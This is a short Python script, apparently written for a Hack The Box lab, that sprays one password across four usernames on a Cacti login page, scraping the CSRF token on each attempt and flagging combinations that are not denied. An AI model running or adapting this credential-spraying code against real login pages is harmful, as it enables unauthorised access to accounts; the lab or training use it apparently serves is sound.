import requests
from bs4 import BeautifulSoup
import re
# import pdb

usernames = [
        "admin",
        "marcus",
        "mhiggins",
        "higgins"
]

url = "http://cacti.monitorsfour.htb/cacti/index.php"
proxy = { "http": "http://localhost:8080" }
data = {
        "action": "login",
        "login_username": "foo",
        "login_password": "foo",
        "__csrf_magic": "",
        }

for user in usernames:
    # Get __csrf_magic token
    res = requests.get(url, proxies=proxy)
    soup = BeautifulSoup(res.text, 'html.parser')
    __csrf_magic_input = soup.find('input', attrs={'name': '__csrf_magic'})
    __csrf_magic = __csrf_magic_input.get('value')

    # Make post request with csrf token
    data['login_username'] = user
    data['login_password'] = 'wonderful1'
    data['__csrf_magic'] = __csrf_magic
    res = requests.post(url, data=data, proxies=proxy)
    soup = BeautifulSoup(res.text, 'html.parser')
    if soup.find(string=re.compile('Access Denied')) == None:
        print(f"[+] might have found working combo: {data['login_username']}:{data['login_password']}")

